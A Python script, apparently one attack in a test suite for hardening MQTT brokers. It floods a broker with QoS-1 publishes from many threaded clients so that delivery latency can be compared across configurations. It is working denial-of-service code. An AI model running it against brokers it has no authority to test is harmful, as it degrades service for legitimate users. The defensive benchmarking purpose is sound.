#!/usr/bin/env python3
"""ATTACK 5 - Publish flooding (DoS).

Threat: many clients publish a high volume of QoS-1 messages to exhaust
broker CPU/RAM and inflate delivery latency for legitimate traffic.

Measure delivery latency separately with benchmark/measure_latency.py,
running it once as a baseline and once while this flood is active.

Expected:  C0 -> latency for legitimate clients spikes.
           C3 -> message_size_limit / max_inflight / receive_maximum /
                 max_queued_* cap the damage.

Usage:  python3 05_publish_flood.py [clients] [msgs_per_client] [payload_bytes]
        defaults: 50 clients x 2000 msgs x 200 bytes
"""
import sys
import time
import threading
from common import make_client, HOST, PORT, target_str

CLIENTS = int(sys.argv[1]) if len(sys.argv) > 1 else 50
MSGS = int(sys.argv[2]) if len(sys.argv) > 2 else 2000
SIZE = int(sys.argv[3]) if len(sys.argv) > 3 else 200

payload = b"X" * SIZE
sent = [0] * CLIENTS


def flood(idx):
    c = make_client(f"flood-{idx}")
    try:
        c.connect(HOST, PORT, 60)
    except Exception as e:
        print(f"[flood-{idx}] connect FAILED: {e}")
        return
    c.loop_start()
    for _ in range(MSGS):
        info = c.publish(f"flood/{idx}", payload, qos=1)
        if info.rc == 0:
            sent[idx] += 1
    c.loop_stop()
    c.disconnect()


def main():
    print(f"[flood] target {target_str()}  {CLIENTS} clients x {MSGS} msgs "
          f"x {SIZE}B  (~{CLIENTS*MSGS} msgs)")
    t0 = time.time()
    threads = [threading.Thread(target=flood, args=(i,)) for i in range(CLIENTS)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    dt = time.time() - t0
    total = sum(sent)
    print(f"[flood] RESULT: sent {total} msgs in {dt:.2f}s "
          f"= {total/dt:,.0f} msg/s")


if __name__ == "__main__":
    main()
